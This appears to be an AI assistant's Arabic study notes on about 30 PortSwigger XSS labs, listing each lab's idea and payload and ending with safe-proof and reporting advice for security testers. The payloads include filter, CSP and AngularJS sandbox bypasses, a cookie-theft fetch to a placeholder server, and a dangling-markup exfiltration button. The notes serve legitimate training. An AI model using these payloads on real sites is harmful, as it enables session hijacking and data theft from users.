أنت محق، مختبرات XSS في PortSwigger أكثر من 8 بكثير. وفقًا للمصادر المتاحة، هناك حوالي **30 مختبرًا** في فئة XSS وحدها . سأقوم بتنظيمها لك في ملاحظة واحدة، مع التركيز على **جوهر كل مختبر والحمولة النموذجية (payload)**، حتى تتمكن من تذكرها بسرعة عند مراجعتها، دون الحاجة لإعادة حلها.

### 📝 ملاحظاتك الكاملة عن مختبرات XSS في PortSwigger

**1. Reflected XSS into HTML context with nothing encoded**
*   **الجوهر**: انعكاس مباشر في HTML دون أي ترميز.
*   **الحمولة**: `<script>alert(1)</script>` 

**2. Stored XSS into HTML context with nothing encoded**
*   **الجوهر**: يتم تخزين المدخلات وعرضها لجميع الزوار.
*   **الحمولة**: `<script>alert(1)</script>` (يُرسل في التعليقات أو النماذج) 

**3. DOM XSS in document.write sink using source location.search**
*   **الجوهر**: إدخال URL يُكتب مباشرة في الصفحة عبر `document.write`. لا يمكن استخدام `<script>`، بل يجب استخدام حدث `onerror`.
*   **الحمولة**: `"><svg onload=alert(1)>` 

**4. DOM XSS in innerHTML sink using source location.search**
*   **الجوهر**: إدخال يُدرج عبر `innerHTML`. `innerHTML` لا ينفذ `<script>`، لذا يجب استخدام `onerror`.
*   **الحمولة**: `<img src=1 onerror=alert(1)>` 

**5. DOM XSS in jQuery anchor href attribute sink using location.search**
*   **الجوهر**: إدخال يُدرج في سمة `href`. استخدم بروتوكول `javascript:`.
*   **الحمولة**: `javascript:alert(document.cookie)` 

**6. DOM XSS in jQuery selector sink using a hashchange event**
*   **الجوهر**: قيمة `hash` تُستخدم في محدد jQuery. استخدم `#` لكسر السياق وإدراج حدث.
*   **الحمولة**: `#<img src=1 onerror=print()>` 

**7. Reflected XSS into attribute with angle brackets HTML-encoded**
*   **الجوهر**: الأقواس الزاوية مشفرة، لكن علامات الاقتباس غير مشفرة، لذا يمكن كسر السمة.
*   **الحمولة**: `" onmouseover="alert(1)` 

**8. Stored XSS into anchor href attribute with double quotes HTML-encoded**
*   **الجوهر**: مخزن في `href`، علامات الاقتباس المزدوجة مشفرة، لكن يمكن استخدام `javascript:`.
*   **الحمولة**: `javascript:alert(1)` (يُرسل في النموذج) 

**9. Reflected XSS into a JavaScript string with angle brackets HTML encoded**
*   **الجوهر**: داخل سلسلة JavaScript، الأقواس الزاوية مشفرة، لكن يمكن كسر السلسلة.
*   **الحمولة**: `';alert(1);//` 

**10. DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded**
*   **الجوهر**: إطار AngularJS يقيّم تعبيرات `{{ }}`. الأقواس الزاوية مشفرة، لكن التعبير لا يزال ينفذ.
*   **الحمولة**: `{{constructor.constructor('alert(1)')()}}` 

**11. Reflected DOM XSS (عبر `eval`)**
*   **الجوهر**: البيانات المنعكسة من الخادم تُمرر إلى `eval()` بعد `JSON.parse`.
*   **الحمولة**: `\"-alert(1)}//` (كسر سياق JSON) 

**12. Stored DOM XSS (عبر `replace` vs `replaceAll`)**
*   **الجوهر**: الفرق في معالجة السلسلة بين `replace` و`replaceAll` يؤدي إلى تجاوز الترميز.
*   **الحمولة**: `<img src=1 onerror=alert(1)>` (يعتمد على السياق المحدد) 

**13. Reflected XSS into a JavaScript string with single quote and backslash escaped**
*   **الجوهر**: علامة الاقتباس المفردة والشرطة المائلة العكسية مهرّبة، لكن يمكن الهروب من كتلة السكريبت مباشرة.
*   **الحمولة**: `</script><script>alert(1)</script>` 

**14. Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped**
*   **الجوهر**: يمكن استخدام الشرطة المائلة العكسية للهروب من الهروب، ثم استخدام `//` للتعليق.
*   **الحمولة**: `\';alert(document.domain);//` 

**15. Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped**
*   **الجوهر**: قالب ES6، استخدم `${...}` للتنفيذ.
*   **الحمولة**: `${alert(1)}` 

**16. Reflected XSS in canonical link tag**
*   **الجوهر**: انعكاس في وسم `<link>`، الأقواس الزاوية مشفرة، لكن يمكن استخدام `accesskey` و`onclick`.
*   **الحمولة**: `'accesskey='x'onclick='alert(1)` (يتطلب Chrome) 

**17. Reflected XSS with some SVG markup allowed**
*   **الجوهر**: معظم الوسوم محظورة، لكن SVG مسموح. استخدم حدث `onbegin` في `<animatetransform>`.
*   **الحمولة**: `"><svg><animatetransform onbegin=alert(1)>` 

**18. Reflected XSS in HTML context with all tags blocked except custom ones**
*   **الجوهر**: يمكن استخدام الوسوم المخصصة، مع `#` للتركيز التلقائي وتفعيل `onfocus`.
*   **الحمولة**: `<xss id=x onfocus=alert(document.cookie) tabindex=1>#x` 

**19. Reflected XSS with event handlers and href attributes blocked**
*   **الجوهر**: جميع الأحداث و`href` محظورة، لكن يمكن استخدام `<animate>` لتعديل `href` ديناميكيًا.
*   **الحمولة**: `<svg><a><animate attributeName=href values=javascript:alert(1) /><text>Click me</text></a></svg>` 

**20. Reflected XSS in a JavaScript URL with some characters blocked**
*   **الجوهر**: داخل `javascript:` URL، الأقواس محظورة، استخدم `throw` مع `onerror` و`toString`.
*   **الحمولة**: `'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'` 

**21. Reflected XSS with AngularJS sandbox escape without strings**
*   **الجوهر**: `$eval` والسلاسل النصية محظورة، استخدم `fromCharCode` و`orderBy`.
*   **الحمولة**: `toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1` 

**22. Reflected XSS with AngularJS sandbox escape and CSP**
*   **الجوهر**: CSP يمنع السكريبتات الخارجية، استخدم `ng-focus` مع `composedPath` و`orderBy`.
*   **الحمولة**: `<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x` 

**23. Reflected XSS protected by CSP, with CSP bypass**
*   **الجوهر**: معامل `token` ينعكس في ترويسة CSP، استخدم `;` لحقن توجيه جديد.
*   **الحمولة**: `?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'` (يتطلب Chrome)

**24. Exploiting XSS to steal cookies**
*   **الجوهر**: إرسال الكوكيز إلى خادم المهاجم.
*   **الحمولة**: `<script>fetch('https://YOUR-SERVER/?'+document.cookie)</script>` 

**25. Exploiting XSS to capture passwords**
*   **الجوهر**: حقن حقل إدخال كلمة مرور مزيف لسرقة كلمات المرور المحفوظة تلقائيًا.
*   **الحمولة**: حقن نموذج مزيف مع `onchange` أو `oninput` لإرسال القيمة 

**26. Exploiting XSS to bypass CSRF defenses**
*   **الجوهر**: استخدام XSS لقراءة CSRF token وإرسال طلب لتغيير البريد الإلكتروني.
*   **الحمولة**: قراءة `csrf` من الصفحة، ثم `fetch` لإرسال طلب POST 

**27. Dangling Markup (CSP blocks all JS)**
*   **الجوهر**: JS محظور تمامًا، لكن يمكن حقن HTML. استخدم `formaction` أو `button` لسرقة البيانات.
*   **الحمولة**: `<button formaction="https://YOUR-SERVER/collect" formmethod="GET">Click</button>` 

**28. DOM XSS using web messages**
*   **الجوهر**: `postMessage` بدون التحقق من الأصل، يمكن التحكم في `location.href`.
*   **الحمولة**: `<iframe src="..." onload="this.contentWindow.postMessage('javascript:print()//http:','*')">` 

**29. DOM XSS using web messages and JSON.parse**
*   **الجوهر**: `postMessage` يوزع عبر `JSON.parse`، بدون التحقق من الأصل.
*   **الحمولة**: `postMessage('{"type":"load-channel","url":"javascript:print()"}','*')` 

**30. DOM XSS in document.write sink using source location.search inside a select element**
*   **الجوهر**: إدخال يُكتب داخل `<select>` عبر `document.write`.
*   **الحمولة**: `</select><img src=1 onerror=alert(1)>` (كسر سياق `select`) 

---

**تذكير أساسي**: عند المراجعة، لا تحفظ الحمولات فقط، بل تذكر **"السياق + القيد"** المقابل لكل مختبر. على سبيل المثال، "في `href` مع حظر `javascript:`، فكر في `animate`" أو "في AngularJS مع حظر السلاسل النصية، استخدم `fromCharCode`". بهذه الطريقة، حتى لو نسيت الحمولة المحددة، يمكنك استنتاجها مرة أخرى.

---

## ✅ حد التوقف وإثبات الضرر للتقرير (Safe PoC & When to Stop)

* **متى تتوقف فوراً (Stop Condition):**
  * توقف بمجرد إثبات تنفيذ JavaScript بشكل غير ضار داخل حسابك الاختباري فقط (مثل إظهار أصل الصفحة `document.domain` دون الوصول لكوكيز مستخدمين آخرين).
  * **لا** تسرق جلسات حقيقية، ولا تُغيّر بيانات مستخدمين، ولا تترك سكريبتات مخزنة (Stored) تؤثر على الزوار.
* **أقل دليل مطلوب لقبول التقرير (Minimal Proof for Triage):**
  * لقطة شاشة تُظهر أثر التنفيذ غير الضار مع ظهور رابط الصفحة (URL) بوضوح.
  * طلب واستجابة HTTP الخام (مع إخفاء الكوكيز والتوكنات الشخصية) التي تُثبت غياب الترميز المناسب للسياق.
  * توضيح السياق (HTML / Attribute / JS / DOM)، ونوع الثغرة (Reflected / Stored / DOM)، وتحديد ما إذا كانت تتطلب تفاعل المستخدم أو لا.
* **ملاحظة لإغلاق التقرير (Impact & Fix):**
  * اشرح التأثير الفعلي حسب صلاحيات المستخدم ووجود `HttpOnly` أو `CSP`.
  * اقترح ترميز المخرجات حسب السياق (Context-aware output encoding)، وتجنب DOM sinks غير الآمنة، وتطبيق سياسة CSP صارمة.
